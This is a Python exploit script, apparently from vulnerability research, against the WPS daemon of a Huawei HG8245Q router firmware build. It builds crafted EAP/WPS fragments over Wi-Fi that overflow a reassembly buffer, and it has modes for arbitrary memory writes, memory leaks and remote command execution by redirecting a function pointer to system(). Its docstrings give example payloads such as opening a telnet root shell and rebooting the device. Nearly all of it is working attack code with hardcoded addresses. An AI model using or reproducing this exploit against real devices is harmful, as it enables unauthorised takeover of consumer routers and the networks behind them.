"""SPC115 live carrier — HG8245Q V300R017C10SPC115, ARM little-endian.

Target facts (from the extracted image, see out/SPC115_TEARDOWN.md):

  wps_monitor        ET_EXEC, non-PIE, base 0x8000
  apEapState         0x5C8C0 (static, 0x1054 bytes)
  frags_received     0x5D0D4  (state + 0x814, 2048 bytes)
  total_bytes_to_recv 0x5D8D4 (frags + 0x800)
  total_received     0x5D8D8  (frags + 0x804)
  next_frag_to_send  0x5D8DC  (frags + 0x808)
  frag_size          0x5D8E0  (frags + 0x80C)
  last_sent          0x5D8F0  (frags + 0x81C)
  last_sent_len      0x5D8F4  (frags + 0x820)
  send_data          0x5D90C  (frags + 0x838)
  system@plt         0x94DC
  declared-total cap CMP R0,#0x800 @ 0x2AAB0

The cap rejects any first fragment whose LF total is above 0x800 *before*
storing it.  It does not bound the copy: the 14 bytes past frags+0x800 are
total_bytes_to_recv, total_received, next_frag_to_send and frag_size.  The
chain below uses that.

Chain (all values little-endian):

  frag1  EAP len 1412, flags LF|MF, declared 0x800
         -> 14-byte header copy + 1396 data, total_received = 0x582
  frag2  EAP len 666, flags MF, last 14 bytes land on frags+0x800
         -> total_bytes_to_recv = 0xFFFFFFFF, total_received = X,
            next_frag_to_send = Y, low half of frag_size = Z
  frag3  EAP len 14+n, flags MF or not, payload lands at frags+X

X is chosen so the frag3 copy lands on the intended field:
  send_data        X = 0x838
  total_received   X = 0x804
  anything else    X = target - 0x5D0D4

Modes
  cap    affectedness probe (declared 0x800, 12-byte LF|MF)
  arm    send_data <- system@plt; the station MAC carries the command; the
         MF FACK calls system(msg_to_send).  <=6 byte command, first byte
         even (unicast), e.g. "ls;#", "reboot"
  write  arbitrary byte write at a 32-bit target; final fragment is non-MF
         so the daemon resets total_received/total_bytes_to_recv afterwards
  leak   next_frag_to_send/frag_size steer sendNextFrag; a follow-up
         WPS_FRAG_ACK makes the AP send `length` bytes from the target
  resend long-command setup (experimental): writes a command string, points
         last_sent at it, send_data <- system@plt, then a silent final
         fragment.  The silent completion is the 9.2 problem — the registrar
         must return WPS_CONT (no send) or last_sent is clobbered.  Test the
         completion shape live before trusting this mode.

Run from the wifit3 checkout:
    uv run python ..\\research\\wpsplinter\\probe_spc115.py <bssid> --ssid <ssid> --channel <ch> --mode cap
"""
from __future__ import annotations

import logging
import time
from dataclasses import dataclass, field
from typing import Optional

from wifit3.campaigns.auth_assoc import Association, WlanTransport, build_client_leaving
from wifit3.campaigns.probe.broadcom_wps import enter_wps, next_event
from wifit3.dot11 import str_to_mac
from wifit3.dot11.wsc import messages as M
from wifit3.dot11.wsc.assoc_ie import WPS_REQ_ENROLLEE, wps_assoc_ie

log = logging.getLogger("spc115")

# ---------------------------------------------------------------------------
# target constants
# ---------------------------------------------------------------------------
STATE_BASE = 0x5C8C0
FRAGS_BASE = 0x5D0D4
SYSTEM_PLT = 0x94DC

FIELD = {
    "total_bytes_to_recv": 0x800,
    "total_received": 0x804,
    "next_frag_to_send": 0x808,
    "frag_size": 0x80C,
    "last_sent": 0x81C,
    "last_sent_len": 0x820,
    "send_data": 0x838,
}

WPS_HDR_LEN = 14
FRAG_MAX = 1398
DECLARED = 0x800

FRAG1_EAP_LEN = WPS_HDR_LEN + FRAG_MAX          # 1412
FRAG1_DATA = FRAG_MAX - 2                       # 1396, LF field dropped by the copy
FRAG2_EAP_LEN = 666                             # 14 + 652
FRAG2_DATA = FRAG2_EAP_LEN - WPS_HDR_LEN        # 652
ARM_T = 0x838                                   # send_data offset from frags
# frag2's post-copy total_received = FRAG2_DATA + the value written at 0x804,
# so the tail must carry the *pre-copy* value, not the target offset.
ARM_PRE = (ARM_T - FRAG2_DATA) & 0xFFFFFFFF     # 0x5AC

# The resend command rides inside frag1's data at frags+0x100.  That is a
# positive offset, so the final chain never has to write a negative target and
# the command survives frag2/frag3 (they only touch 0x582..0x83B).
RESEND_CMD_OFF = 0x100
RESEND_CMD_ADDR = FRAGS_BASE + RESEND_CMD_OFF


def _u32(v: int) -> bytes:
    """SPC115 userland is little-endian ARM."""
    return (v & 0xFFFFFFFF).to_bytes(4, "little")


def _u16(v: int) -> bytes:
    return (v & 0xFFFF).to_bytes(2, "little")


def _wsc(eap_id: int, payload: bytes, opcode: int = M.WSC_MSG,
         declared: Optional[int] = None, mf: bool = False) -> bytes:
    eap_id &= 0xFF
    flags = (M.WSC_FLAG_MORE_FRAGMENTS if mf else 0) | \
            (M.WSC_FLAG_LENGTH_FIELD if declared is not None else 0)
    body = (bytes([M.EAP_TYPE_EXPANDED]) + M.WFA_VENDOR_ID + M.WFA_VENDOR_TYPE_SIMPLECONFIG
            + bytes([opcode, flags])
            + (declared.to_bytes(2, "big") if declared is not None else b"")
            + payload)
    return M._eapol_eap(M.EAP_RESPONSE, eap_id, body)


def frag1(eap_id: int, opcode: int = M.WSC_MSG, body: bytes = b"",
          command: bytes = b"") -> bytes:
    """First fragment: LF|MF, declared 0x800, 1398 bytes of WPS data.

    ``body`` lands at frags_received+14 (the start of the reassembled WPS
    data); ``command`` lands at frags_received+0x100 and is the string the
    resend path later hands to system().

    The command is NUL-terminated one byte past its last byte.  system()
    takes a C string and reads to the first NUL, so without an explicit
    terminator it would run the ``A`` filler that follows the command — a
    bare ``telnetd -l /bin/sh -p 2323`` becomes ``...2323AAAA…`` and the
    trailing argument is rejected.  A command that already ends in a shell
    comment (``;#``) masks the filler, but relying on that is fragile; the
    terminator makes every command length work.
    """
    data = bytearray(b"A" * FRAG1_DATA)
    if len(body) > FRAG1_DATA:
        raise ValueError("frag1 body too long")
    data[0:len(body)] = body
    if command:
        off = RESEND_CMD_OFF - WPS_HDR_LEN      # 0xF2 within the data copy
        if off + len(command) >= FRAG1_DATA:
            raise ValueError("frag1 command too long (no room for the NUL terminator)")
        data[off:off + len(command)] = command
        data[off + len(command)] = 0
    return _wsc(eap_id, bytes(data), opcode=opcode, declared=DECLARED, mf=True)


def tail14(total_bytes: int, total_received: int,
           next_frag: int = 0, frag_size: int = 0) -> bytes:
    """Exactly the 14 bytes that land on frags+0x800..0x80D."""
    return (_u32(total_bytes) + _u32(total_received)
            + _u32(next_frag) + _u16(frag_size))


def frag2(eap_id: int, tail: bytes, opcode: int = M.WSC_MSG) -> bytes:
    if len(tail) != 14:
        raise ValueError("frag2 tail must be exactly 14 bytes")
    return _wsc(eap_id, b"B" * (FRAG2_DATA - 14) + tail, opcode=opcode, mf=True)


def frag3(eap_id: int, payload: bytes, mf: bool = False,
          opcode: int = M.WSC_MSG) -> bytes:
    return _wsc(eap_id, payload, opcode=opcode, mf=mf)


def fack_frame(eap_id: int) -> bytes:
    return _wsc(eap_id, b"", opcode=M.WSC_FRAG_ACK)


def cap_frame(eap_id: int, declared: int = DECLARED) -> bytes:
    return _wsc(eap_id, b"\x00" * 12, declared=declared, mf=True)


def resend_body() -> bytes:
    """Minimal WPS body: Version TLV + Message Type TLV (ACK)."""
    return b"\x10\x4a\x00\x01\x10" + b"\x10\x22\x00\x01\x02"


def resend_block(cmd_addr: int, cmd_len: int) -> bytes:
    """The 0x24 bytes written at frags-0x10 (state+0x804).

    total_received is set so the post-copy re-read lands on 24 (header + body);
    next_frag is reset to msg_to_send so FRAGMENTING is false; last_sent points
    at the command buffer; send_data is not touched here.
    """
    body = resend_body()
    total_after = WPS_HDR_LEN + len(body)          # 24
    block = bytearray(0x24)
    block[0x00:0x04] = _u32((total_after - len(block)) & 0xFFFFFFFF)
    block[0x04:0x08] = _u32(0x5C8D0)          # next_frag = msg_to_send
    block[0x08:0x0C] = _u32(0)                # frag_size
    block[0x0C:0x10] = _u32(0)                # ap_m2d_len
    block[0x10:0x14] = _u32(0)                # ap_m2d_data
    block[0x14:0x18] = _u32(0)                # flags
    block[0x18:0x1C] = _u32(cmd_addr)         # last_sent
    block[0x1C:0x20] = _u32(cmd_len)          # last_sent_len
    block[0x20:0x24] = _u32(0)                # resent_count
    return bytes(block)


def command_mac(cmd: str) -> str:
    """A unicast MAC whose six bytes are the command; the daemon's sendEapol
    copies it to msg_to_send[0..5] before calling the hijacked send_data."""
    raw = cmd.encode("latin-1")
    if len(raw) > 6:
        raise ValueError(f"command must fit in 6 bytes, got {len(raw)}")
    mac = bytearray(raw.ljust(6, b"\x00"))
    if mac[0] & 1:
        raise ValueError(f"first byte 0x{mac[0]:02x} is multicast; pick a command "
                         f"starting with an even ASCII byte (ls, nc, reboot)")
    if mac in (b"\x00" * 6, b"\xff" * 6):
        raise ValueError("invalid station MAC")
    return ":".join("%02x" % b for b in mac)


# ---------------------------------------------------------------------------
# event helpers
# ---------------------------------------------------------------------------
async def _await_eap(transport, wait: float, accept):
    deadline = time.monotonic() + wait
    while (remaining := deadline - time.monotonic()) > 0:
        ev = await next_event(transport, min(0.5, remaining))
        if ev is None:
            continue
        if getattr(ev, "leave_frame", 0):
            return ev
        if ev.eap is not None and accept(ev.eap):
            return ev
    return None


async def _await_fack(transport, eap_id: int, wait: float):
    expected = (eap_id + 1) & 0xFF
    return await _await_eap(transport, wait, lambda e:
        e.eap_code == M.EAP_REQUEST and e.eap_id == expected
        and e.wsc_opcode == M.WSC_FRAG_ACK and not e.raw_wsc_attrs)


async def _await_leak(transport, eap_id: int, length: int, wait: float):
    expected = (eap_id + 1) & 0xFF
    return await _await_eap(transport, wait, lambda e:
        e.eap_code == M.EAP_REQUEST and e.eap_id == expected
        and len(e.raw_wsc_attrs) == length)


async def _await_any(transport, wait: float):
    deadline = time.monotonic() + wait
    while (remaining := deadline - time.monotonic()) > 0:
        ev = await next_event(transport, min(0.5, remaining))
        if ev is not None:
            return ev
    return None


@dataclass
class Result:
    mode: str
    assoc: bool = False
    eap_id: Optional[int] = None
    frames_sent: int = 0
    reply: str = ""
    leaked: bytes = b""
    extra: dict = field(default_factory=dict)


# ---------------------------------------------------------------------------
# carrier
# ---------------------------------------------------------------------------
async def fire(iface, ap, mode: str = "cap", *, cmd: str = "ls;#",
               system_plt: int = SYSTEM_PLT, target: Optional[int] = None,
               data: bytes = b"", length: int = 64, advance: int = FRAG_MAX,
               cap_declared: int = DECLARED, opcode: int = M.WSC_MSG,
               mac: Optional[str] = None, wait: float = 5.0) -> Result:
    if mode not in {"cap", "arm", "write", "leak", "resend"}:
        raise ValueError(mode)
    if mode in {"write", "leak"} and target is None:
        raise ValueError(f"{mode} mode needs a target")
    if mode == "write" and not data:
        raise ValueError("write mode needs data")
    if mode == "leak" and not 1 <= length <= advance <= FRAG_MAX:
        raise ValueError("leak requires 1 <= length <= advance <= 1398")

    bssid = str_to_mac(ap.bssid.lower())
    if mode == "arm":
        our_mac_str = command_mac(cmd)
    elif mac:
        our_mac_str = command_mac(mac)
    else:
        our_mac_str = None
    await iface.set_channel(ap.channel)
    fake_mac = await iface.set_fake_mac(our_mac_str, bssid)
    if fake_mac is None:
        raise RuntimeError(f"{iface.name}: adapter cannot active-monitor")
    our_mac = str_to_mac(fake_mac)

    transport = WlanTransport(iface, bssid, our_mac)
    assoc = Association(iface, ap.bssid.lower(), ap.ssid or "", ap.channel,
                        our_mac=our_mac,
                        assoc_trailer_ies=wps_assoc_ie(WPS_REQ_ENROLLEE, False))
    result = Result(mode=mode)

    async def send(payload_1x: bytes) -> None:
        await transport.send_no_wait(M.build_data_frame(bssid, our_mac, bssid, payload_1x))
        result.frames_sent += 1

    assoc.start()
    transport.start()
    try:
        if not await assoc.associate():
            result.reply = f"assoc failed: {assoc.fail_reason}"
            return result
        result.assoc = True

        _identity_id, wsc_start_id, early = await enter_wps(transport, send)
        if early is not None:
            result.reply = f"AP ended WPS early: {early.describe()}"
            return result
        if wsc_start_id is None:
            result.reply = "no WSC_START"
            return result
        current_id = wsc_start_id
        result.eap_id = current_id

        if mode == "cap":
            await send(cap_frame(current_id, cap_declared))
            fack_id = (current_id + 1) & 0xFF
            ev = await _await_eap(transport, wait, lambda e:
                (e.is_eap_failure and e.eap_id in (current_id, fack_id))
                or (e.eap_code == M.EAP_REQUEST and e.eap_id == fack_id
                    and e.wsc_opcode == M.WSC_FRAG_ACK and not e.raw_wsc_attrs))
            result.reply = ev.describe() if ev else "silence"
            return result

        # ---- shared three-fragment prologue --------------------------------
        async def prologue(x_value: int, next_frag: int = 0, frag_size: int = 0,
                           opcode_: int = opcode, body: bytes = b"",
                           command: bytes = b""):
            """frag1 + frag2; returns (next_eap_id, error)."""
            nonlocal current_id
            await send(frag1(current_id, opcode_, body, command))
            ev = await _await_fack(transport, current_id, wait)
            if ev is None or ev.eap is None:
                return None, "no FACK after frag1"
            current_id = ev.eap.eap_id
            await send(frag2(current_id, tail14(0xFFFFFFFF, x_value,
                                                next_frag, frag_size), opcode_))
            ev = await _await_fack(transport, current_id, wait)
            if ev is None or ev.eap is None:
                return None, "no FACK after frag2"
            current_id = ev.eap.eap_id
            return current_id, ""

        if mode == "arm":
            nid, err = await prologue(ARM_PRE)
            if err:
                result.reply = err
                return result
            await send(frag3(nid, _u32(system_plt), mf=True))
            # The daemon calls sendFACK -> sendEapol -> send_data (now system).
            # No real FACK is sent; silence is the success case.
            ev = await _await_any(transport, min(wait, 3.0))
            result.reply = (f"command {cmd!r} fired at send_data -> system@0x{system_plt:x}"
                            + ("" if ev is None else f"; AP: {ev.describe()}"))
            return result

        if mode == "write":
            x = (target - FRAGS_BASE - FRAG2_DATA) & 0xFFFFFFFF
            nid, err = await prologue(x)
            if err:
                result.reply = err
                return result
            await send(frag3(nid, data, mf=False))
            ev = await _await_any(transport, wait)
            result.reply = (f"wrote {len(data)} bytes at 0x{target:08x}"
                            + ("" if ev is None else f"; AP: {ev.describe()}"))
            return result

        if mode == "leak":
            x = ARM_PRE                    # T = 0x838, so the tail is written
            nid, err = await prologue(x, next_frag=target - advance,
                                      frag_size=advance + length)
            if err:
                result.reply = err
                return result
            await send(fack_frame(nid))
            ev = await _await_leak(transport, nid, length, wait)
            if ev is None or ev.eap is None:
                result.reply = ev.describe() if ev else "silence after FRAG_ACK"
                return result
            result.leaked = bytes(ev.eap.raw_wsc_attrs)
            result.reply = f"{len(result.leaked)} bytes from 0x{target:x}"
            return result

        # ---- resend: command rides in frag1, final block sets last_sent -----
        # The caller must already have written send_data = system@plt in an
        # earlier session.  This chain plants the command at frags+0x100 and
        # points last_sent at it; the ACK completion must be silent.
        cmd_addr = RESEND_CMD_ADDR
        body = resend_body()
        block = resend_block(cmd_addr, len(data))
        nid, err = await prologue((FIELD["total_received"] - FRAG2_DATA) & 0xFFFFFFFF,
                                  opcode_=M.WSC_ACK, body=body, command=data)
        if err:
            result.reply = err
            return result
        await send(frag3(nid, block, mf=False, opcode=M.WSC_ACK))
        ev = await _await_any(transport, wait)
        if ev is None:
            # Silent completion: last_sent survived.  A registrar in
            # EAP_START_SEND calls ap_eap_sm_resend_last_sent() directly when
            # it sees an Enrollee identity, so the timer is not needed.
            await send(M.eap_identity_response((nid + 1) & 0xFF, M.ENROLLEE_IDENTITY))
            ev2 = await _await_any(transport, 2.0)
            result.reply = (f"silent completion; identity trigger sent for 0x{cmd_addr:08x} "
                            f"({len(data)} bytes)"
                            + ("" if ev2 is None else f"; AP: {ev2.describe()}"))
        else:
            result.reply = (f"completion: {ev.describe()} — last_sent was clobbered; "
                            f"the long command did not arm")
        return result
    finally:
        try:
            await iface.send_no_wait(build_client_leaving(bssid, our_mac))
        finally:
            transport.stop()
            assoc.stop()
            await iface.clear_fake_mac()
